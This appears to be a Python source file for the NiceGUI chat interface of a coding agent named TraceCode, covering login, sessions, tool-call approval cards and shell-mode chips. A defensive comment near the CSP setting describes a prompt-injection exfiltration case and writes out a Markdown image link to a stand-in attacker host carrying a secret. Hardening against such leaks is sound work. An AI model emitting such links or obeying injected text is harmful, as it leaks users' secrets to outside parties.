"""NiceGUI pages: login, session list, live chat with tool cards and approvals.

    /                 new conversation (the session is created at the first message)
    /s/{session_id}   one conversation

The page holds no turn state. It polls its `ChatState` (see state.py) on a short
timer and redraws only the items that changed, so a page that is reloaded, or a
second tab, just attaches to the same state.
"""

from __future__ import annotations

import json
from typing import Any

from nicegui import app, ui

from ..client import ApprovalAnswer, NotFoundError, ServerInfo, SessionInfo
from .state import ChatState, Registry
from .transcript import (
    AssistantText,
    Injected,
    Item,
    Note,
    Reasoning,
    ToolCard,
    Transcript,
    TurnSummary,
    UserText,
    call_summary,
    usage_line,
)

TICK_S = 0.15  # how often a page looks for changes (streamed text is redrawn at most this often)
MAX_OUTPUT_CHARS = 20_000  # tool output shown in a card; the model got the full (or offloaded) text

STATUS_ICONS = {
    "queued": ("schedule", "grey"), "awaiting": ("front_hand", "orange"), "ok": ("check_circle", "positive"),
    "error": ("error", "negative"), "denied": ("block", "grey"), "invalid": ("warning", "orange"),
    "unanswered": ("cancel", "grey"),
}
ANSWER_LABELS = {"allow_once": "已允许一次", "allow_always": "已总是允许", "deny": "已拒绝"}
# shell mode -> (chip text, color, tooltip)
SHELL_CHIPS = {
    "host": ("shell：本机", "orange", "模型可以在本机工作区里执行命令（每条命令都需要你批准）"),
    "docker": ("shell：沙箱", "positive", "命令在一次性容器里执行：无网络、只挂载工作区"),
    "none": ("shell：关闭", "grey", "这个服务没有 shell 工具，模型不能执行命令"),
}
NOTE_CLASSES = {"info": "text-grey-7", "warning": "text-orange-9", "error": "text-negative"}


# Model output is untrusted (a prompt injection can make the model write anything): DOMPurify
# strips scripts and handlers from rendered Markdown, and this policy keeps the browser from
# loading images or media from elsewhere, so `![](https://attacker/?q=<secret>)` sends nothing.
CSP = "img-src 'self' data: blob:; media-src 'self'; frame-ancestors 'none'"


async def _security_headers(request: Any, call_next: Any) -> Any:
    response = await call_next(request)
    response.headers.setdefault("Content-Security-Policy", CSP)
    response.headers.setdefault("X-Content-Type-Options", "nosniff")
    response.headers.setdefault("Referrer-Policy", "no-referrer")
    return response


def register_pages(registry: Registry) -> None:
    """Pages and security headers on NiceGUI's app (call before `ui.run`)."""
    app.middleware("http")(_security_headers)

    @ui.page("/")
    async def new_chat() -> None:
        _page(registry, None)

    @ui.page("/s/{session_id}")
    async def chat(session_id: str) -> None:
        _page(registry, session_id)


def _page(registry: Registry, session_id: str | None) -> None:
    ui.page_title("TraceCode")
    browser_id = str(app.storage.browser.get("id", ""))
    # every page is a new NiceGUI page: apply the browser's chosen theme, or it falls back to the system's
    theme = ui.dark_mode(registry.dark_for(browser_id))
    key = registry.key_for(browser_id)
    if key is None:
        _login(registry, browser_id)
    else:
        ChatPage(registry, key, browser_id, session_id, theme)


async def toggle_theme(registry: Registry, browser_id: str, theme: Any) -> None:
    """Flip the theme and remember it for this browser. While following the system (value None),
    ask the browser which one is showing, so the first click always changes what you see."""
    current = theme.value
    if current is None:
        try:
            current = bool(await ui.run_javascript(
                "window.matchMedia('(prefers-color-scheme: dark)').matches"))
        except Exception:  # no answer (e.g. the tab is gone): assume light
            current = False
    theme.set_value(not current)
    registry.set_dark(browser_id, not current)


def _login(registry: Registry, browser_id: str) -> None:
    async def submit() -> None:
        try:
            ok = await registry.login(browser_id, key_input.value or "")
        except Exception as e:  # server down, wrong URL
            ui.notify(f"无法连接服务端 {registry.base_url}：{e}", type="negative")
            return
        if ok:
            ui.navigate.reload()
        else:
            ui.notify("API key 无效", type="negative")

    with ui.card().classes("absolute-center w-96"):
        ui.label("TraceCode").classes("text-h6")
        ui.label(f"服务端：{registry.base_url}").classes("text-xs text-grey-7")
        key_input = ui.input("API key", password=True, password_toggle_button=True).classes("w-full").mark("api-key")
        key_input.on("keydown.enter", submit)
        ui.button("登录", on_click=submit).classes("w-full").mark("login")


class ChatPage:
    def __init__(self, registry: Registry, key: str, browser_id: str, session_id: str | None, theme: Any) -> None:
        self.registry, self.key, self.browser_id, self.theme = registry, key, browser_id, theme
        self.session_id = session_id
        self.state: ChatState | None = registry.state(key, session_id) if session_id else None
        self.sessions: list[SessionInfo] = []
        self._turns_seen = -1
        self._running: bool | None = None
        self._load_started = False
        self._build()
        ui.timer(TICK_S, self.tick)

    # --- layout ---------------------------------------------------------------------------------------------------

    def _build(self) -> None:
        with ui.header().classes("items-center py-1 px-3"):
            ui.button(icon="menu", on_click=lambda: drawer.toggle()).props("flat round dense color=white")
            ui.label("TraceCode").classes("text-subtitle1 text-weight-medium")
            ui.label(self.registry.base_url).classes("text-xs opacity-70 gt-sm")
            ui.space()
            # filled in by `show_info` once GET /info answers
            with ui.row().classes("items-center no-wrap gap-1 min-w-0").mark("server-info") as self.info_row:
                self.workspace_icon = ui.icon("folder", size="xs").classes("opacity-80")
                self.workspace_label = ui.label("…").classes("text-xs font-mono ellipsis").mark("workspace")
                self.shell_chip = ui.chip("", color="grey", text_color="white").props("dense square") \
                    .classes("text-xs").mark("shell")
            self.info_row.set_visibility(False)
            ui.button(icon="dark_mode", on_click=lambda: toggle_theme(self.registry, self.browser_id, self.theme)) \
                .props("flat round dense color=white").tooltip("深色 / 浅色").mark("theme")
            if not self.registry.default_key:
                ui.button(icon="logout", on_click=self.logout).props("flat round dense color=white").tooltip("退出登录")

        with ui.left_drawer(value=True, bordered=True).classes("p-2") as drawer:
            ui.button("新对话", icon="add", on_click=lambda: ui.navigate.to("/")).classes("w-full").mark("new-chat")
            self.session_list = ui.list().props("dense").classes("w-full mt-2")

        self.box = ui.column().classes("w-full max-w-3xl mx-auto gap-3 pb-4")
        self.view = ChatView(self.box, self.answer)
        if self.state is None:
            with self.box:
                ui.label("有什么可以帮你？").classes("text-h5 text-grey-6 self-center mt-24")

        with ui.footer().classes("bg-transparent"), ui.column().classes("w-full max-w-3xl mx-auto gap-1"):
            with ui.row().classes("w-full items-end no-wrap gap-2"):
                self.input = ui.textarea(placeholder="输入消息：Enter 发送，Shift+Enter 换行") \
                    .props("autogrow outlined dense bg-color=white input-class=max-h-48") \
                    .classes("flex-grow text-black").mark("prompt")
                # Enter sends the textarea's own value: the value-sync event may not have reached the
                # server yet (seen right after page load). Not while an input method is composing
                # (e.g. picking Chinese characters).
                self.input.on("keydown.enter.exact", self.send_typed,
                              js_handler="(e) => { if (!e.isComposing && e.keyCode !== 229) "
                                         "{ e.preventDefault(); emit(e.target.value); } }")
                self.send_btn = ui.button(icon="send", on_click=lambda: self.send()).props("round").mark("send")
                self.stop_btn = ui.button(icon="stop", on_click=self.stop).props("round color=negative").mark("stop")
                self.stop_btn.set_visibility(False)
            with ui.row().classes("items-center gap-2 text-xs text-grey-5"):
                self.spinner = ui.spinner(size="xs")
                self.spinner.set_visibility(False)
                self.status = ui.label("")

    # --- periodic sync --------------------------------------------------------------------------------------------

    async def tick(self) -> None:
        if not self._load_started:
            self._load_started = True
            await self.load()
        state = self.state
        if state is None:
            return
        state.seen()
        if self.view.sync(state.transcript, now=state.clock()):
            # follow the stream unless the user scrolled up to read
            ui.run_javascript("if (window.innerHeight + window.scrollY >= document.body.scrollHeight - 300) "
                              "window.scrollTo(0, document.body.scrollHeight)")
        running = state.running
        if running != self._running:
            self._running = running
            self.send_btn.set_visibility(not running)
            self.stop_btn.set_visibility(running)
            self.spinner.set_visibility(running)
            self.status.set_text("运行中…" if running else "")
        if state.turns_finished != self._turns_seen:
            self._turns_seen = state.turns_finished
            if state.turns_finished:
                await self.load_sessions()

    async def load(self) -> None:
        await self.load_info()
        await self.load_sessions()
        if self.state is None:
            return
        try:
            await self.state.load()
        except NotFoundError:
            self.state.transcript.note("error", f"会话不存在：{self.session_id}")
        except Exception as e:
            self.state.transcript.note("error", f"加载会话失败：{type(e).__name__}: {e}")

    async def load_info(self) -> None:
        try:
            info = await self.registry.info(self.key)
        except Exception as e:
            ui.notify(f"无法获取服务端信息：{e}", type="warning")
            return
        self.show_info(info)

    def show_info(self, info: ServerInfo) -> None:
        if info.workspace:
            where, tip = info.workspace, f"工作区（本地单用户模式）：{info.workspace}"
        else:
            where, tip = "用户隔离工作区", "多用户模式：每个用户一个独立目录，位于服务端数据目录下"
        self.workspace_label.set_text(where)
        self.workspace_label.tooltip(tip)
        text, color, shell_tip = SHELL_CHIPS.get(info.shell, (f"shell：{info.shell}", "grey", ""))
        self.shell_chip.set_text(text)
        self.shell_chip.props(f"color={color}")
        if shell_tip:
            self.shell_chip.tooltip(shell_tip)
        self.info_row.set_visibility(True)

    async def load_sessions(self) -> None:
        try:
            self.sessions = await self.registry.sessions(self.key)
        except Exception as e:
            ui.notify(f"无法获取会话列表：{e}", type="warning")
            return
        running = self.registry.running(self.key)
        self.session_list.clear()
        with self.session_list:
            for s in self.sessions:
                current = s.id == self.session_id
                with ui.item(on_click=lambda sid=s.id: ui.navigate.to(f"/s/{sid}")) \
                        .classes("rounded-borders" + (" bg-blue-1 text-black" if current else "")):
                    with ui.item_section():
                        ui.item_label(s.title or "（空会话）").classes("ellipsis")
                        ui.item_label(f"{s.updated_at[:16].replace('T', ' ')} · {s.message_count} 条").props("caption")
                    if s.id in running:
                        with ui.item_section().props("side"):
                            ui.spinner(size="xs")

    # --- actions --------------------------------------------------------------------------------------------------

    async def send_typed(self, e: Any) -> None:
        await self.send(e.args if isinstance(e.args, str) else None)

    async def send(self, typed: str | None = None) -> None:
        text = (self.input.value if typed is None else typed or "").strip()
        if not text:
            return
        state = self.state
        if state is not None and state.running:
            ui.notify("上一轮还在运行", type="warning")
            return
        if state is not None and not state.loaded:
            ui.notify("会话尚未加载完成", type="warning")
            return
        self.input.set_value("")
        if state is None:  # new conversation: create it, start the turn, then move to its page
            try:
                sid = await self.registry.client(self.key).create_session()
            except Exception as e:
                ui.notify(f"创建会话失败：{e}", type="negative")
                self.input.set_value(text)
                return
            state = self.registry.state(self.key, sid)
            state.loaded = True  # brand new: no history to fetch
            state.start(text)
            ui.navigate.to(f"/s/{sid}")
            return
        state.start(text)

    def stop(self) -> None:
        if self.state is not None:
            self.state.stop()

    def answer(self, approval_id: str, answer: ApprovalAnswer) -> None:
        if self.state is None or not self.state.answer(approval_id, answer):
            ui.notify("这个审批已经结束（超时或已在别处回答）", type="warning")

    def logout(self) -> None:
        self.registry.logout(self.browser_id)
        ui.navigate.to("/")


# --- transcript rendering -----------------------------------------------------------------------------------------

class ChatView:
    """One element per transcript item; redraws an item only when its `rev` changed."""

    def __init__(self, box: ui.column, on_answer: Any) -> None:
        self.box = box
        self.on_answer = on_answer
        self.transcript: Transcript | None = None
        self.version = -1
        self.rows: dict[int, Row] = {}

    def sync(self, t: Transcript, *, now: float) -> bool:
        """Bring the page up to date with `t`; True if anything was redrawn."""
        if t is not self.transcript:  # history (re)loaded: start over
            self.box.clear()
            self.rows, self.transcript, self.version = {}, t, -1
        changed = t.version != self.version
        if changed:
            for item in t.items:
                row = self.rows.get(item.id)
                if row is None:
                    with self.box:
                        self.rows[item.id] = make_row(item, self.on_answer)
                elif row.rev != item.rev:
                    row.update(item)
            self.version = t.version
        for row in self.rows.values():
            row.tick(now)
        return changed


class Row:
    def __init__(self, item: Item) -> None:
        self.rev = item.rev

    def update(self, item: Item) -> None:
        self.rev = item.rev

    def tick(self, now: float) -> None:
        pass


class UserRow(Row):
    def __init__(self, item: UserText) -> None:
        super().__init__(item)
        with ui.chat_message(name="你", sent=True).classes("self-end max-w-full"):
            ui.label(item.text).classes("whitespace-pre-wrap break-words")


class TextRow(Row):
    def __init__(self, item: AssistantText) -> None:
        super().__init__(item)
        with ui.element("div").classes("w-full").mark("assistant") as self.root:
            self.md = ui.markdown(item.text)  # sanitized with DOMPurify by default
        self.update(item)

    def update(self, item: AssistantText) -> None:  # type: ignore[override]
        super().update(item)
        self.md.set_content(item.text)
        if item.discarded:
            self.root.classes("line-through opacity-50").tooltip("这次调用失败后已重试，这段输出被丢弃")


class ReasoningRow(Row):
    def __init__(self, item: Reasoning) -> None:
        super().__init__(item)
        with ui.expansion("思考过程", icon="psychology").classes("w-full text-grey-7").props("dense"):
            self.label = ui.label(item.text).classes("whitespace-pre-wrap text-sm")

    def update(self, item: Reasoning) -> None:  # type: ignore[override]
        super().update(item)
        self.label.set_text(item.text)


class ToolRow(Row):
    def __init__(self, item: ToolCard, on_answer: Any) -> None:
        super().__init__(item)
        self.on_answer = on_answer
        self.deadline: float | None = None
        self.countdown: ui.label | None = None
        self._shown: int | None = None
        self.card = ui.card().classes("w-full p-2 gap-1").props("flat bordered").mark("tool")
        self._render(item)

    def update(self, item: ToolCard) -> None:  # type: ignore[override]
        super().update(item)
        self._render(item)

    def _render(self, item: ToolCard) -> None:
        self.card.clear()
        a = item.approval
        waiting = a is not None and a.answer is None
        self.deadline = a.deadline if waiting and a is not None else None
        self.countdown, self._shown = None, None
        with self.card:
            with ui.row().classes("w-full items-center no-wrap gap-2"):
                if item.status == "running":
                    ui.spinner(size="sm")
                else:
                    icon, color = STATUS_ICONS.get(item.status, ("help", "grey"))
                    ui.icon(icon, color=color, size="sm")
                prefix = f"[{item.agent}] " if item.agent else ""
                ui.label(prefix + call_summary(item.name, item.input, 100)).classes("font-mono text-sm ellipsis")
                ui.space()
                if item.detail:
                    ui.label(item.detail).classes("text-xs text-grey-6 ellipsis")
            if waiting and a is not None:
                ui.code(json.dumps(item.input, ensure_ascii=False, indent=2), language="json").classes("w-full text-xs")
                with ui.row().classes("items-center gap-2"):
                    ui.label(f"需要你的批准（{a.effect or 'tool'}）").classes("text-orange-9 text-sm")
                    self.countdown = ui.label("").classes("text-xs text-grey-6")
                with ui.row().classes("gap-2"):
                    aid = a.approval_id
                    ui.button("允许一次", on_click=lambda: self.on_answer(aid, "allow_once")) \
                        .props("dense unelevated color=primary").mark("allow-once")
                    ui.button("总是允许", on_click=lambda: self.on_answer(aid, "allow_always")) \
                        .props("dense outline color=primary").mark("allow-always")
                    ui.button("拒绝", on_click=lambda: self.on_answer(aid, "deny")) \
                        .props("dense outline color=negative").mark("deny")
            elif a is not None and a.answer is not None:
                timeout = "（超时，自动拒绝）" if a.reason == "timeout" else ""
                ui.label(f"审批：{ANSWER_LABELS.get(a.answer, a.answer)}{timeout}").classes("text-xs text-grey-6")
            if item.output:
                clipped = item.output if len(item.output) <= MAX_OUTPUT_CHARS else (
                    item.output[:MAX_OUTPUT_CHARS] + f"\n... ({len(item.output) - MAX_OUTPUT_CHARS:,} more chars)")
                with ui.expansion("输出", value=item.status in ("error", "invalid")).props("dense").classes("w-full"):
                    ui.label(clipped).classes("font-mono text-xs whitespace-pre-wrap break-all max-h-96 overflow-auto")

    def tick(self, now: float) -> None:
        if self.countdown is None or self.deadline is None:
            return
        left = max(0, int(self.deadline - now))
        if left != self._shown:
            self._shown = left
            self.countdown.set_text(f"{left} 秒后自动拒绝")


class InjectedRow(Row):
    def __init__(self, item: Injected) -> None:
        super().__init__(item)
        title = item.text.strip().splitlines()[0][:80] if item.text.strip() else "（空）"
        with ui.expansion(f"系统附加：{title}", icon="info").props("dense").classes("w-full text-xs text-grey-6"):
            ui.label(item.text).classes("whitespace-pre-wrap text-xs")


class NoteRow(Row):
    def __init__(self, item: Note) -> None:
        super().__init__(item)
        ui.label(item.text).classes(f"text-sm {NOTE_CLASSES.get(item.level, '')}").mark(f"note-{item.level}")


class SummaryRow(Row):
    def __init__(self, item: TurnSummary) -> None:
        super().__init__(item)
        color = "text-grey-6" if item.outcome == "done" else "text-orange-9"
        ui.label(usage_line(item)).classes(f"text-xs {color}").mark("turn-summary")


def make_row(item: Item, on_answer: Any) -> Row:
    match item:
        case UserText():
            return UserRow(item)
        case AssistantText():
            return TextRow(item)
        case Reasoning():
            return ReasoningRow(item)
        case ToolCard():
            return ToolRow(item, on_answer)
        case Injected():
            return InjectedRow(item)
        case Note():
            return NoteRow(item)
        case TurnSummary():
            return SummaryRow(item)
    raise TypeError(f"unknown transcript item: {type(item).__name__}")

